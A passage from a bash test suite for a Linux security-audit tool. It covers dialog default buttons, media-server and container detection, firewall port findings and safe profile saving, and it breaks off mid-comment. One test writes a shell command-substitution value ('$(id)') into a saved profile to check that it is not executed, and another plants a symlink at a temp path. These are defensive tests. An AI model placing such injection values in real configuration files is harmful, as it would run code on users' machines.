        dlgs() { python3 -I -c 'import json, sys
for line in open(sys.argv[1]):
    d = json.loads(line)
    print(d["primary"], d["kind"], d["buttons"][-1]["label"], sep="/", end=";")' "$1"; }
        # Apply, where the Apply window gave no usable answer: with and
        # without a warning, Enter is "Skip".
        APP_OUT='{"choice":"rm"}'; : > "$W/app-all.jsonl"; : > "$W/app-q"
        _fix_warnings() { :; }; apply_change "true" "" > /dev/null 2>&1; r1=$?
        _fix_warnings() { echo "x|Something stops working"; }; apply_change "true" "" > /dev/null 2>&1; r2=$?
        [[ $r1 -eq 2 && $r2 -eq 2 && "$(grep '"buttons"' "$W/app-all.jsonl" > "$W/app-dlg.jsonl"; dlgs "$W/app-dlg.jsonl")" == "1/question/Apply;1/warning/Apply;" ]] && echo "apply-fallback-enter-is-skip"
        # Undo: the older of two runs is picked, "Undo anyway" is pressed,
        # the first step's window is closed with Stop. Enter was Cancel,
        # then "Keep it"; nothing was undone.
        (
            STATE_DIR="$W/undo-prim"; mkdir -p "$STATE_DIR/undo/20250101-000000" "$STATE_DIR/undo/20250102-000000"
            for r in 20250101-000000 20250102-000000; do
                printf '%s\n' '#!/usr/bin/env bash' '# TITLE: A change' 'set -uo pipefail' "touch '$W/undo-prim/ran'" > "$STATE_DIR/undo/$r/01-undo.sh"
            done
            : > "$W/app-all.jsonl"
            printf '%s\n' '{"button":1,"tag":"20250101-000000"}' '{"button":1}' '{"button":0}' '{"button":0}' > "$W/app-q"
            run_undo > /dev/null 2>&1
            [[ "$(dlgs "$W/app-all.jsonl")" == "1/question/OK;0/warning/Undo anyway;1/question/Undo it;0/info/OK;" && ! -e "$W/undo-prim/ran" \
               && -e "$STATE_DIR/undo/20250101-000000/01-undo.sh" ]] && echo "undo-enter-is-cancel-then-keep-it"
        )
        # kdialog cannot be told its default button: a marked question
        # uses its warning dialog.
        (
            _ui_dialog() { return 4; }; _kd() { printf '%s ' "$@" >> "$W/kd-kinds"; echo >> "$W/kd-kinds"; return 1; }
            _kd_answer() { _kd "$@"; }
            UI_MODE=kde; : > "$W/kd-kinds"
            ui_yesno "q" Y N y; ui_yesno "q" Y N y careful; ui_yesno "q" Y N n warn
            ui_choice3 "q" "" Y N C; ui_choice3 "q" "" Y N C careful; ui_choice3 "q" "" Y N C warn
            [[ "$(grep -oE -- '--(warning)?yesno(cancel)? ' "$W/kd-kinds" | tr -d '\n')" == "--yesno --warningyesno --warningyesno --yesnocancel --warningyesnocancel --warningyesnocancel " ]] \
                && echo "careful-questions-use-the-kdialog-warning"
        )
        # Enter presses kdialog's Yes place in every question (since 19.12):
        # unless Yes is the default, No is put there, and the answer is read
        # back the other way round; Esc or closing (exit 2) is never Yes.
        (
            _ui_dialog() { return 4; }
            _kd() { printf '%s|' "$2" "$4" >> "$W/kd-swap"; echo >> "$W/kd-swap"; return "$KD_RC"; }
            _kd_answer() { _kd "$@"; }
            UI_MODE=kde; : > "$W/kd-swap"; out=""
            for q in "y" "y careful" "n" "n warn"; do
                for KD_RC in 0 1 2; do
                    # shellcheck disable=SC2086 # $q is two words on purpose
                    ui_yesno "q" Y N $q; out+="$?"
                done
                out+=" "
            done
            for q in ":n" "careful:n" "warn:y" ":y"; do
                for KD_RC in 0 1 2; do
                    ui_choice3 "q" "" Y N C "${q%%:*}" "${q#*:}"; out+="$?"
                done
                out+=" "
            done
            want=""; for p in "Y|N|" "N|Y|" "N|Y|" "N|Y|" "N|Y|" "N|Y|" "N|Y|" "Y|N|"; do want+="$p $p $p "; done
            [[ "$out" == "012 101 101 101 102 102 102 012 " && "$(tr '\n' ' ' < "$W/kd-swap")" == "$want" ]] && echo "kdialog-enter-is-not-yes" \
               || echo "kdialog answers: $out / $(tr '\n' ' ' < "$W/kd-swap")"
            # kdialog failing (255) is no answer: the question goes on to the
            # next way of asking. Here nobody is left to ask, and a marked
            # question is then "no" even when its default is "yes".
            _kd_answer() { UI_MODE=none; return 255; }
            UI_MODE=kde; ui_choice3 "q" "" Apply Skip Stop careful; r1=$?
            UI_MODE=kde; ui_yesno "q" "Undo anyway" Cancel n warn; r2=$?
            UI_MODE=kde; ui_yesno "q" Remove Cancel y careful; r3=$?
            UI_MODE=kde; ui_yesno "q" "Roll back" "Leave it" y warn; r4=$?
            [[ "$r1$r2$r3$r4" == 1111 ]] && echo "kdialog-failure-asks-on" || echo "kdialog failure gave $r1$r2$r3$r4"
        )
        # Exit 1 means "yes" in a swapped question: only when kdialog itself
        # said so. A wrapper that fails (here: no desktop user) is kdialog
        # failing, never an answer.
        (
            _ui_dialog() { return 4; }; _ui_fallback() { UI_MODE=none; }
            _as_desktop_user() { return 1; }
            UI_MODE=kde; RUN_TMP="$W/kd-wrap-rt"; mkdir -p "$RUN_TMP"
            ui_choice3 "q" "" Apply Skip Stop careful; r1=$?
            UI_MODE=kde; ui_yesno "q" "Undo anyway" Cancel n warn; r2=$?
            UI_MODE=kde; ui_yesno "Remove the app?" Remove Cancel y careful < /dev/null; r4=$?
            [[ "$r1" == 1 && "$r2" == 1 && "$r4" == 1 && -e "$RUN_TMP/kdialog-failed" ]] && echo "kdialog-wrapper-failure-is-not-yes"
            # ... while kdialog's own exit 1 (the button with the yes answer) is yes.
            rm -f "$RUN_TMP/kdialog-failed"; UI_MODE=kde
            _as_desktop_user() { shift 1; [[ "$1" == XDG_CONFIG_HOME=* ]] && shift; "$@"; }
            mkdir -p "$W/kd-own-bin"; printf '#!/bin/sh\nexit 1\n' > "$W/kd-own-bin/kdialog"; chmod 755 "$W/kd-own-bin/kdialog"
            PATH="$W/kd-own-bin:$PATH"
            ui_choice3 "q" "" Apply Skip Stop careful; r3=$?
            [[ "$r3" == 0 ]] && echo "kdialog-own-exit-1-is-yes" || echo "own exit 1 gave $r3"
            # ... and its 0 and 2 are Skip and Stop; 3 is kdialog failing.
            got=""
            for k in 0 2 3; do
                rm -f "$RUN_TMP/kdialog-failed"; UI_MODE=kde
                printf '#!/bin/sh\nexit %s\n' "$k" > "$W/kd-own-bin/kdialog"
                ui_choice3 "q" "" Apply Skip Stop careful; got+="$?$([[ -e "$RUN_TMP/kdialog-failed" ]] && echo f || true) "
            done
            [[ "$got" == "1 2 1f " ]] && echo "kdialog-own-exits-mapped" || echo "own exits gave: $got"
        )
        # Every question whose Yes changes the PC there and then is marked.
        marked=1
        for q in 'echo warn || echo careful)"' '"Roll back" "Leave it" "y" careful' '"Undo anyway" "Cancel" "n" warn' \
                 '"Undo it" "Keep it" "Stop" careful' '"${verb}" "Cancel" "y" careful' '"Set it up" "Cancel" "y" careful' '"Update" "Not now" "y" careful'; do
            grep -qF -- "$q" "$HERE"/../lib/fixes.sh "$HERE"/../lib/install.sh "$HERE"/../lib/update.sh || { marked=0; echo "not marked: $q"; }
        done
        [[ "$(grep -cF '"Remove" "Cancel" "y" careful' "$HERE/../lib/install.sh")" -eq 2 && $marked -eq 1 ]] && echo "root-changing-questions-are-marked"
    )

    # The real detection rules: Steam alone does not mean Remote Play is
    # used, the default gaming answer does not mean a game server is
    # hosted, and Sunshine's admin port is not a streaming port.
    (
        _have() { [[ "$1" == steam ]]; }; _flatpak_installed() { return 1; }
        USE_GAMING=1; USE_STREAMING=0; USE_SSH=0; USE_SHARING=0; USE_DEV=0; DETECTED=(); _FEATURE_SEEN=()
        [[ "$(feature_status remote_play)" == unknown$'\t'"Steam is installed" && "$(feature_status game_server)" == unknown$'\t' \
           && "$(feature_status anticheat)" == in$'\t'"Steam is installed" ]] \
            && USE_STREAMING=1 && [[ "$(feature_status remote_play)" == in$'\t'* ]] && echo "detect-honest-steam-and-servers"
        [[ -z "$(_ports_affects "!" s 47990/tcp)" && "$(_ports_affects "!" s 47990/tcp 47989/tcp)" == "sunshine!|s" ]] && echo "sunshine-admin-port-not-streaming"
    )

    # Media server: found from system and user services, Flatpaks and
    # container images (Jellyfin, Plex, Emby); chosen with --use media, in
    # the wizard and the saved answers; its listening ports are expected
    # only when this PC is one, and named as a media server when it is not.
    (
        DESKTOP_USER="$U"; IS_PORTABLE_HW=0
        _have() { return 1; }; _unit_state() { echo disabled; }; _user_unit_state() { echo disabled; }
        _unit_active() { [[ "$1" == "${T_UNIT:-}" ]]; }
        _user_unit_active() { [[ "$2" == "${T_UUNIT:-}" ]]; }
        _flatpak_installed() { [[ "$1" == "${T_FP:-}" ]]; }
        # Each running container with its ID; T_NOID one the engine gave no ID for.
        _ctr_images() {
            [[ -n "${T_IMG:-}" ]] && printf '%s\t0123456789ab\n' "$T_IMG"
            [[ -n "${T_NOID:-}" ]] && printf '%s\t\n' "$T_NOID"
            return 0
        }
        got=""
        for t in T_UNIT=jellyfin.service T_UNIT=plexmediaserver.service T_UNIT=emby-server.service T_UNIT=navidrome.service \
                 T_UNIT=minidlna.service T_UUNIT=jellyfin.service T_FP=org.jellyfin.JellyfinServer T_FP=media.emby.EmbyServer \
                 T_IMG=docker.io/jellyfin/jellyfin:latest T_IMG=docker.io/plexinc/pms-docker:latest T_IMG=lscr.io/linuxserver/plex:latest \
                 T_IMG=docker.io/emby/embyserver:latest T_IMG=docker.io/plexinc/plexamp:1 T_IMG=ghcr.io/x/jellyfin-web:1 \
                 T_IMG=localhost:5000/jellyfin T_NOID=docker.io/jellyfin/jellyfin:latest T_NONE=x; do
            T_UNIT=""; T_UUNIT=""; T_FP=""; T_IMG=""; T_NOID=""; printf -v "${t%%=*}" '%s' "${t#*=}"
            _MEDIA_LOOKED=0; USE_MEDIA=0; detect_usecases
            got+="${DETECTED["media"]:--}|${USE_MEDIA};"
        done
        want="Jellyfin is set up as a service (jellyfin.service)|1;Plex is set up as a service (plexmediaserver.service)|1;"
        want+="Emby is set up as a service (emby-server.service)|1;Navidrome is set up as a service (navidrome.service)|1;"
        want+="MiniDLNA is set up as a service (minidlna.service)|1;Jellyfin is set up as a service of ${U}|1;"
        want+="Jellyfin is installed (Flatpak)|1;Emby is installed (Flatpak)|1;"
        want+="Jellyfin runs in a container (docker.io/jellyfin/jellyfin:latest)|1;Plex runs in a container (docker.io/plexinc/pms-docker:latest)|1;"
        want+="Plex runs in a container (lscr.io/linuxserver/plex:latest)|1;Emby runs in a container (docker.io/emby/embyserver:latest)|1;-|0;-|0;"
        want+="Jellyfin runs in a container (localhost:5000/jellyfin)|1;-|0;-|0;"
        [[ "$got" == "$want" ]] && echo "media-detected-with-reason" || echo "media detection gave: $got"
        # Only the image's own name counts: not jellyfin-web, jellyfin-vue or plexamp.
        _img_named lscr.io/linuxserver/jellyfin:10.10 jellyfin && _img_named jellyfin jellyfin \
            && _img_named "docker.io/jellyfin/jellyfin@sha256:ab" jellyfin && ! _img_named ghcr.io/jellyfin/jellyfin-vue:unstable jellyfin \
            && ! _img_named docker.io/x/jellyfin-web jellyfin && ! _img_named docker.io/plexinc/plexamp plex pms-docker \
            && echo "media-image-names-anchored"
        # Found once per run; every server found is listed for the firewall.
        T_UNIT=plexmediaserver.service; T_FP=org.jellyfin.JellyfinServer; T_IMG=""; _MEDIA_LOOKED=0; detect_usecases
        T_UNIT=""; T_FP=""
        [[ "$(_media_servers | cut -f1 | tr '\n' ' ')" == "plex jellyfin " && "$(feature_status media)" == in$'\t'"Plex is set up as a service (plexmediaserver.service)" ]] \
            && echo "media-found-once-all-listed"
        # A system service and a user service are told apart.
        T_UNIT=""; T_UUNIT=jellyfin.service; _MEDIA_LOOKED=0; h1=$(_media_servers | cut -f3)
        T_UNIT=jellyfin.service; _MEDIA_LOOKED=0; h2=$(_media_servers | cut -f3)
        T_UUNIT=""; _MEDIA_LOOKED=0; h3=$(_media_servers | cut -f3); T_UNIT=""
        [[ "$h1" == "uunit:jellyfin.service" && "$h2" == "unit:jellyfin.service uunit:jellyfin.service" && "$h3" == "unit:jellyfin.service" ]] \
            && echo "media-system-and-user-units-apart"
    )
    (
        # The container images come from root's Docker and Podman and from
        # the desktop user's Podman; images of other apps are ignored. The
        # user's Podman is asked only once they have used it (asking creates
        # their container storage).
        DESKTOP_USER="$U"; _as_desktop_user() { _as_user "$DESKTOP_USER" "$@"; }
        DESKTOP_UID=1777; DESKTOP_HOME="$W/media-home"; rm -rf "$DESKTOP_HOME"; mkdir -p "$DESKTOP_HOME"
        : > "$W/podman-user.log"; chmod 666 "$W/podman-user.log"
        cp "$STUB/podman" "$W/podman.bak"
        stub podman << PODMAN
#!/bin/bash
if [[ "\$*" == "ps --format {{.State}} {{.Image}} {{.ID}} @@{{.Ports}}" && \$(id -u) -ne 0 ]]; then
    echo called >> "$W/podman-user.log"; echo "running ghcr.io/hotio/jellyfin:release 0123456789ab"; echo "paused docker.io/plexinc/pms-docker:latest abcabcabcabc"
elif [[ "\$*" == "ps -a --format {{.State}} {{.Image}} {{.ID}} @@{{.Ports}}" ]]; then
    echo "running ghcr.io/hotio/jellyfin:release 0123456789ab"; echo "exited docker.io/plexinc/pms-docker:latest fedcba987654"
fi
exit 0
PODMAN
        _MEDIA_LOOKED=0
        out=$(_media_servers)
        [[ -z "$out" && ! -s "$W/podman-user.log" && ! -e "$DESKTOP_HOME/.local/share/containers" ]] \
            && echo "media-user-podman-not-asked-unused" || echo "unused podman gave: $out"
        mkdir -p "$DESKTOP_HOME/.local/share/containers/storage"
        _MEDIA_LOOKED=0
        out=$(_media_servers); imgs=$(_ctr_images)
        cp "$W/podman.bak" "$STUB/podman"
        [[ "$out" == $'jellyfin\tJellyfin runs in a container (ghcr.io/hotio/jellyfin:release)\tctr cid:0123456789ab' && -s "$W/podman-user.log" ]] \
            && echo "media-user-container-found" || echo "media containers gave: $out"
        # Only running containers are asked for: a stopped Plex (listed by
        # "ps -a" only) is not a server here.
        [[ -n "$imgs" && "$out" != *plex* && "$imgs" != *pms-docker* ]] && echo "media-stopped-container-not-found"
    )
    (
        # --use media, the saved answers, the summary, the wizard's answer.
        ( parse_args --use media,dev; _apply_cli_use
          [[ "$USE_MEDIA" == 1 && "$USE_DEV" == 1 && "$USE_SHARING" == 0 && "$USE_GAMING" == 0 ]] ) \
            && [[ "$( (parse_args --use medium) 2>&1)" == "Unknown use for --use: medium" ]] && echo "media-cli-use"
        MS="$W/media-state"; rm -rf "$MS"; STATE_DIR="$MS"; _SET_USE=0
        USE_GAMING=1; USE_STREAMING=0; USE_DEV=0; USE_SSH=0; USE_SHARING=0; USE_MEDIA=1; USE_PORTABLE=0; FIX_MODE=confirm; DEEP=0; REPORT_DIR=/r
        save_profile; USE_MEDIA=0; USE_GAMING=0; load_profile
        grep -qx 'USE_MEDIA=1' "$MS/profile.conf" && [[ "$USE_MEDIA" == 1 && "$USE_GAMING" == 1 ]] \
            && [[ "$(_usecase_summary)" == "gaming, media server" ]] && echo "media-profile-round-trip"
        printf 'USE_MEDIA=$(id)\n' >> "$MS/profile.conf"; load_profile
        [[ "$USE_MEDIA" == 1 ]] && echo "media-profile-checked"
        # The profile is written to a new file of its own (a link under the
        # old fixed temp name is not written through), and a folder in its
        # place is not written into: the save fails and leaves no temp file.
        # The link at the old fixed name only guards against going back to
        # the old code: the new code never uses that name.
        echo keep > "$W/profile-target"; ln -sfn "$W/profile-target" "$MS/profile.conf.tmp"
        p1=1; save_profile || p1=0
        rm -f "$MS/profile.conf.tmp"; mv "$MS/profile.conf" "$W/profile.saved"; mkdir "$MS/profile.conf"
        p2=0; save_profile || p2=1
        rmdir "$MS/profile.conf"; mv "$W/profile.saved" "$MS/profile.conf"
        [[ $p1 -eq 1 && $p2 -eq 1 && "$(cat "$W/profile-target")" == keep && -z "$(find "$MS" -maxdepth 1 -name 'profile.conf.*' -print -quit)" ]] \
            && grep -qx 'USE_MEDIA=1' "$MS/profile.conf" && echo "profile-saved-through-own-temp"
        [[ "$(_wizard_answer '{"use":["media","sharing"],"fix":true,"deep":false,"action":"start","report_dir":"/r"}')" == "use media,sharing"* ]] \
            && OS_PRETTY="Bazzite" CHASSIS=desktop DISK_ENCRYPTED=yes && DETECTED=(["media"]="Jellyfin is installed (Flatpak)") \
            && python3 -I -c 'import json,sys; d=json.loads(sys.argv[1]); assert d["answers"]["use"]==["gaming","media"] and d["detected"]=={"media":"Jellyfin is installed (Flatpak)"}' "$(_wizard_input)" \
            && echo "media-wizard-answer-and-input"
    )
    (
        # Listening media servers: expected with the media use, otherwise a
        # reachable service that is named as a media server. (Its port is in
        # the zone's 1025-65535, so the port fix can block it: "stops it".)
        F_SEV=(); F_CHECK=(); F_TITLE=(); F_DETAIL=(); F_MANUAL=(); F_FIX=(); F_STATE=(); F_NOW=(); F_AFTER=(); F_WARN=(); F_VERIFY=(); F_RECHECK=(); F_AFFECT=(); F_KEYX=()
        FINDINGS_FILE=""; CURRENT_CHECK=check_listening_services; CHECK_NOTE=()
        _listeners() { printf 'tcp\t0.0.0.0\t8096\tjellyfin\t4200\nudp\t0.0.0.0\t32414\tPlex?Media?Serv\t4300\n'; }
        _reachable() { return 0; }; _stale_port_entries() { :; }
        # lib/fwreach.py: every socket open from any address, through the
        # default zone's range 1025-65535 (which bsc-block can block).
        fwr_fake open
        # Jellyfin and Plex are found here as services, and their processes
        # (4200, 4300) run in them; 4400 is a program named jellyfin started
        # by hand, 4500 the Jellyfin Flatpak, 4600 a Podman container.
        MR="$W/media-root"; rm -rf "$MR"
        mkdir -p "$MR/proc/4200" "$MR/proc/4300" "$MR/proc/4400" "$MR/proc/4500" "$MR/proc/4600"
        echo "0::/system.slice/jellyfin.service" > "$MR/proc/4200/cgroup"
        echo "0::/user.slice/user-1000.slice/user@1000.service/app.slice/plexmediaserver.service" > "$MR/proc/4300/cgroup"
        echo "0::/user.slice/user-1000.slice/session-2.scope" > "$MR/proc/4400/cgroup"
        echo "0::/user.slice/user-1000.slice/user@1000.service/app.slice/app-flatpak-org.jellyfin.JellyfinServer-77.scope" > "$MR/proc/4500/cgroup"
        echo "0::/machine.slice/libpod-0123456789abcdef0123456789abcdef0123456789abcdef0123456789abcdef.scope/container" > "$MR/proc/4600/cgroup"
        # 4700-4900: the same unit, Flatpak and rootless container in another
        # account's session (uid 1001); 4950 a unit of that name below
        # another system service.
        mkdir -p "$MR/proc/4700" "$MR/proc/4800" "$MR/proc/4900" "$MR/proc/4950" "$MR/proc/4960"
        echo "0::/user.slice/user-1001.slice/user@1001.service/app.slice/plexmediaserver.service" > "$MR/proc/4700/cgroup"
        echo "0::/user.slice/user-1001.slice/user@1001.service/app.slice/app-flatpak-org.jellyfin.JellyfinServer-78.scope" > "$MR/proc/4800/cgroup"
        echo "0::/user.slice/user-1001.slice/user@1001.service/user.slice/libpod-0123456789abcdef0123456789abcdef.scope/container" > "$MR/proc/4900/cgroup"
        echo "0::/system.slice/other.service/jellyfin.service" > "$MR/proc/4950/cgroup"
        echo "0::/user.slice/user-1000.slice/user@1000.service/user.slice/libpod-0123456789abcdef0123456789abcdef.scope/container" > "$MR/proc/4960/cgroup"
        AUDIT_ROOT="$MR"; DESKTOP_UID=1000
        _media_servers() { printf 'jellyfin\tJellyfin is set up as a service (jellyfin.service)\tunit:jellyfin.service\nplex\tPlex is set up as a service of %s\tuunit:plexmediaserver.service\n' "$U"; }
        # Jellyfin (pid 4200) runs as root, Plex as the desktop user.
        _proc_owner() { if [[ "$1" == 4200 ]]; then echo root; else echo "$U"; fi; }
        [[ "$(USE_MEDIA=1 _listener_known jellyfin 8096 tcp 4200)" == "Jellyfin media server" && "$(USE_MEDIA=1 _listener_known 'Plex?Media?Serv' 32400 tcp 4300)" == "Plex media server" ]] \
            && ! USE_MEDIA=0 _listener_known jellyfin 8096 tcp 4200 > /dev/null && echo "media-listener-known-only-with-use"
        # Only the server's own ports are expected (Jellyfin's DLNA plugin
        # included), not every port its process opens.
        [[ "$(USE_MEDIA=1 _listener_known jellyfin 1900 udp 4200)" == "Jellyfin media server" ]] && ! USE_MEDIA=1 _listener_known jellyfin 9999 tcp 4200 > /dev/null \
            && ! USE_MEDIA=1 _listener_known 'Plex?Media?Serv' 8096 tcp 4300 > /dev/null && echo "media-own-ports-only"
        # A program's name is not enough: the process must run in the
        # service, Flatpak or container the server was found as.
        ! USE_MEDIA=1 _listener_known jellyfin 8096 tcp 4400 > /dev/null && ! USE_MEDIA=1 _listener_known jellyfin 8096 tcp > /dev/null \
            && ! _media_server_of jellyfin 4400 > /dev/null && [[ "$(_media_server_of jellyfin 4200)" == jellyfin ]] \
            && ! _media_server_of jellyfin 4300 > /dev/null \
            && _pid_in_media 4500 flatpak:org.jellyfin.JellyfinServer && ! _pid_in_media 4500 flatpak:org.jellyfin.Jellyfin \
            && _pid_in_media 4600 ctr cid:0123456789ab && ! _pid_in_media 4600 unit:jellyfin.service && ! _pid_in_media 4400 ctr unit:jellyfin.service \
            && ! _pid_in_media 4200 && ! _pid_in_media x unit:jellyfin.service && echo "media-by-found-server-not-name"
        # Another account's unit, Flatpak or rootless container is not the
        # server found here; the desktop user's rootless container is.
        _pid_in_media 4300 uunit:plexmediaserver.service && ! _pid_in_media 4700 uunit:plexmediaserver.service \
            && ! _pid_in_media 4800 flatpak:org.jellyfin.JellyfinServer && ! _pid_in_media 4900 ctr \
            && ! _pid_in_media 4950 unit:jellyfin.service && _pid_in_media 4960 ctr cid:0123456789ab && ! _pid_in_media 4200 unit:plexmediaserver.service \
            && ! DESKTOP_UID="" _pid_in_media 4300 uunit:plexmediaserver.service && ! USE_MEDIA=1 _listener_known 'Plex?Media?Serv' 32400 tcp 4700 > /dev/null \
            && echo "media-other-account-not-the-server"
        # A system unit is only system.slice/NAME, a user unit only the
        # desktop user's app.slice/NAME (or NAME right under user@UID.service):
        # not a unit of that name deeper down, nor one kind for the other.
        mkdir -p "$MR/proc/5100" "$MR/proc/5110"
        echo "0::/user.slice/user-1000.slice/user@1000.service/app.slice/x.slice/jellyfin.service" > "$MR/proc/5100/cgroup"
        echo "0::/user.slice/user-1000.slice/user@1000.service/jellyfin.service" > "$MR/proc/5110/cgroup"
        _pid_in_media 4200 unit:jellyfin.service && ! _pid_in_media 4200 uunit:jellyfin.service \
            && ! _pid_in_media 4300 unit:plexmediaserver.service && ! _pid_in_media 5100 unit:jellyfin.service \
            && ! _pid_in_media 5100 uunit:jellyfin.service && _pid_in_media 5110 uunit:jellyfin.service \
            && ! _pid_in_media 5110 unit:jellyfin.service && echo "media-unit-system-or-user-exact-place"
        # Podman's --cgroups=split (Quadlet): UNIT.service/libpod-payload-ID,
        # root's in system.slice and the desktop user's in app.slice; only a
        # container found here (its ID, 12 or 64 characters either way) counts.
        cq="0123456789abcdef0123456789abcdef0123456789abcdef0123456789abcdef"
        mkdir -p "$MR/proc/5200" "$MR/proc/5210" "$MR/proc/5220"
        echo "0::/system.slice/media.service/libpod-payload-${cq}" > "$MR/proc/5200/cgroup"
        echo "0::/user.slice/user-1000.slice/user@1000.service/app.slice/media.service/libpod-payload-${cq}/init" > "$MR/proc/5210/cgroup"
        echo "0::/user.slice/user-1001.slice/user@1001.service/app.slice/media.service/libpod-payload-${cq}" > "$MR/proc/5220/cgroup"
        # Either ID may be the short form (12 characters) of the other.
        mkdir -p "$MR/proc/5240"
        echo "0::/system.slice/media.service/libpod-payload-${cq:0:12}" > "$MR/proc/5240/cgroup"
        _pid_in_media 5200 ctr cid:0123456789ab && _pid_in_media 5210 ctr cid:0123456789ab && _pid_in_media 5200 ctr cid:fedcba987654 cid:0123456789ab \
            && ! _pid_in_media 5200 ctr && ! _pid_in_media 5200 ctr cid:fedcba987654 && ! _pid_in_media 5210 ctr cid:fedcba987654 \
            && ! _pid_in_media 5220 ctr cid:0123456789ab && ! _pid_in_media 5200 cid:0123456789ab \
            && _pid_in_media 5200 ctr "cid:${cq}" && _pid_in_media 5240 ctr "cid:${cq}" && _pid_in_media 5240 ctr cid:0123456789ab \
            && ! _pid_in_media 5240 ctr "cid:fedcba9876543210${cq#0123456789abcdef}" \
            && echo "media-quadlet-container-by-id"
        # Docker's or Podman's own scope (docker-ID.scope, libpod-ID.scope)
        # counts only for a container found here, by its ID (either one the
        # short form); with no IDs found, no container does (one of another
        # image could be named jellyfin too).
        mkdir -p "$MR/proc/5230"
        echo "0::/system.slice/docker-${cq}.scope" > "$MR/proc/5230/cgroup"
        _pid_in_media 4600 ctr cid:0123456789ab && _pid_in_media 4960 ctr "cid:${cq}" && _pid_in_media 5230 ctr "cid:${cq}" \
            && ! _pid_in_media 4600 ctr cid:fedcba987654 && ! _pid_in_media 4960 ctr cid:fedcba987654 \
            && ! _pid_in_media 5230 ctr cid:fedcba987654 && ! _pid_in_media 5230 ctr && ! _pid_in_media 4960 ctr && ! _pid_in_media 4600 ctr \
            && echo "media-scope-container-by-id"
        # A media container without its ID is not found: none of its
        # processes is taken for it and none of its ports is opened.
        (
            _unit_active() { return 1; }; _unit_state() { echo disabled; }; _flatpak_installed() { return 1; }
            # (_media_servers is stubbed above: take the real one.)
            eval "$(sed -n '/^_media_servers() {/,/^}/p' "$HERE/../lib/wizard.sh")"
            DESKTOP_USER=""; _MEDIA_LOOKED=0
            _ctr_images() { printf 'docker.io/jellyfin/jellyfin:latest\t\nlscr.io/linuxserver/plex:latest\tnot-an-id\n'; }
            out=$(_media_servers); _media_servers > /dev/null
            m1=$(_media_server_of jellyfin 4600); m2=$(_media_server_of jellyfin 5230)
            _MEDIA_LOOKED=0; _ctr_images() { printf 'docker.io/jellyfin/jellyfin:latest\t0123456789ab\n'; }
            out2=$(_media_servers); _media_servers > /dev/null
            [[ -z "$out" \
               && -z "$m1" && -z "$m2" && "$out2" == $'jellyfin\tJellyfin runs in a container (docker.io/jellyfin/jellyfin:latest)\tctr cid:0123456789ab' \
               && "$(_media_server_of jellyfin 4600)" == jellyfin ]] && echo "media-container-without-id-matches-nothing"
        )
        # Players and clients are not media servers: Plexamp, Plex HTPC, Kodi.
        ! _media_proc Plexamp > /dev/null && ! _media_proc 'Plex?HTPC' > /dev/null && ! _media_proc 'Plex?Desktop' > /dev/null \
            && ! USE_MEDIA=1 _listener_known Plexamp 32500 tcp > /dev/null && [[ "$(_media_proc 'Plex?DLNA?Serve')" == plex ]] \
            && echo "media-plexamp-not-a-server"
        ! _media_proc kodi > /dev/null && ! _media_proc kodi.bin > /dev/null && ! USE_MEDIA=1 _listener_known kodi.bin 8080 tcp > /dev/null \
            && echo "media-kodi-not-a-server"
        # mDNS answers stay mDNS whoever listens, with or without the media use.
        [[ "$(USE_MEDIA=0 _listener_known jellyfin 5353 udp)" == "mDNS device discovery" && "$(USE_MEDIA=1 _listener_known jellyfin 5353 udp)" == "mDNS device discovery" ]] \
            && echo "media-mdns-stays-mdns"
        mapfile -t P < <(_ports_affects "!" s 8096/tcp 32400/tcp 32412/udp 4533/tcp)
        [[ "${P[*]}" == "media!|s" ]] && echo "media-ports-to-feature"
        [[ "$(_ports_affects "!" s 1900/udp)" == "media!|s" ]] && echo "media-ssdp-to-feature"
        # A port is the media server's only when a server that uses it is
        # found here: 4533 (Navidrome) and 8200 (MiniDLNA, also Vault and
        # Duplicati) are not, with Jellyfin and Plex found.
        [[ -z "$(_ports_affects "!" s 4533/tcp)" && -z "$(_ports_affects "!" s 8200/tcp)" \
           && "$(_port_typical 8200/tcp)" == "MiniDLNA's default port, also used by Vault and Duplicati" ]] \
            && ( _media_servers() { printf 'minidlna\tx\tunit:minidlna.service\n'; }
                 [[ "$(_ports_affects "!" s 8200/tcp)" == "media!|s" && "$(_port_typical 8200/tcp)" == "MiniDLNA (found on this PC)" \
                    && -z "$(_ports_affects "!" s 8096/tcp)" ]] ) && echo "media-port-only-for-found-server"
        # With the media use, a server on a port that is not one of its own is
        # still reported, and not told to choose the media use again.
        _listeners() { printf 'tcp\t0.0.0.0\t9999\tjellyfin\t4200\n'; }
        F_SEV=(); F_TITLE=(); F_DETAIL=(); F_AFFECT=(); CHECK_NOTE=(); USE_MEDIA=1
        check_listening_services
        [[ "${F_TITLE[0]}" == "1 service(s) can be reached from your network" && "${F_DETAIL[0]}" == *"not one of its usual ones"* \
           && "${F_DETAIL[0]}" != *"--use media"* ]] && echo "media-unusual-port-with-use"
        _listeners() { printf 'tcp\t0.0.0.0\t8096\tjellyfin\t4200\nudp\t0.0.0.0\t32414\tPlex?Media?Serv\t4300\n'; }
        # Both ports open to the LAN through the default zone's range,
        # which the bsc-block fix can block.
        _fw_running() { return 0; }
        F_SEV=(); F_TITLE=(); F_DETAIL=(); F_AFFECT=(); CHECK_NOTE=()
        USE_MEDIA=0; DETECTED=(); _FEATURE_SEEN=()
        check_listening_services
        [[ "${F_TITLE[0]}" == "2 service(s) can be reached from your network" && "${F_DETAIL[0]}" == *"8096/tcp  jellyfin (pid 4200, unit jellyfin.service)  on 0.0.0.0 - Jellyfin media server"* \
           && "${F_DETAIL[0]}" == *'choose "Media server" in the setup'* && "${F_AFFECT[0]}" == "media!|"* \
           && "${CHECK_NOTE["check_listening_services"]}" == *"Media server (Jellyfin, Plex)"*"Plex Remote Access"* ]] && echo "media-off-named-in-finding"

        # When the helper is not sure of a way in (a rule it cannot
        # evaluate), the fix leaves the ports as they are, so the media
        # server is only named ("~").
        (
            fwr_fake open $'unknown\ttable ip x\teth0\tipv4\tany\ta rule it cannot evaluate'
            F_SEV=(); F_TITLE=(); F_DETAIL=(); F_AFFECT=(); CHECK_NOTE=(); _FEATURE_SEEN=()
            check_listening_services
            [[ "${F_TITLE[0]}" == "2 service(s) can be reached from your network" && "${F_AFFECT[0]}" == "media~|"* ]] && echo "media-off-not-closable-left-alone"
        )
        [[ "${CHECK_NOTE["check_listening_services"]}" == *" Jellyfin runs as root"* && "${CHECK_NOTE["check_listening_services"]}" != *"Plex runs as root"* ]] \
            && echo "media-root-note-only-for-root"
        # A zone whose name has odd characters (the helper shows them as
        # "?"): the port fix, a policy of this tool's own, blocks the port
        # all the same. An unused port entry of that zone is not offered:
        # the entry fix does not pass such a name to firewall-cmd (manual
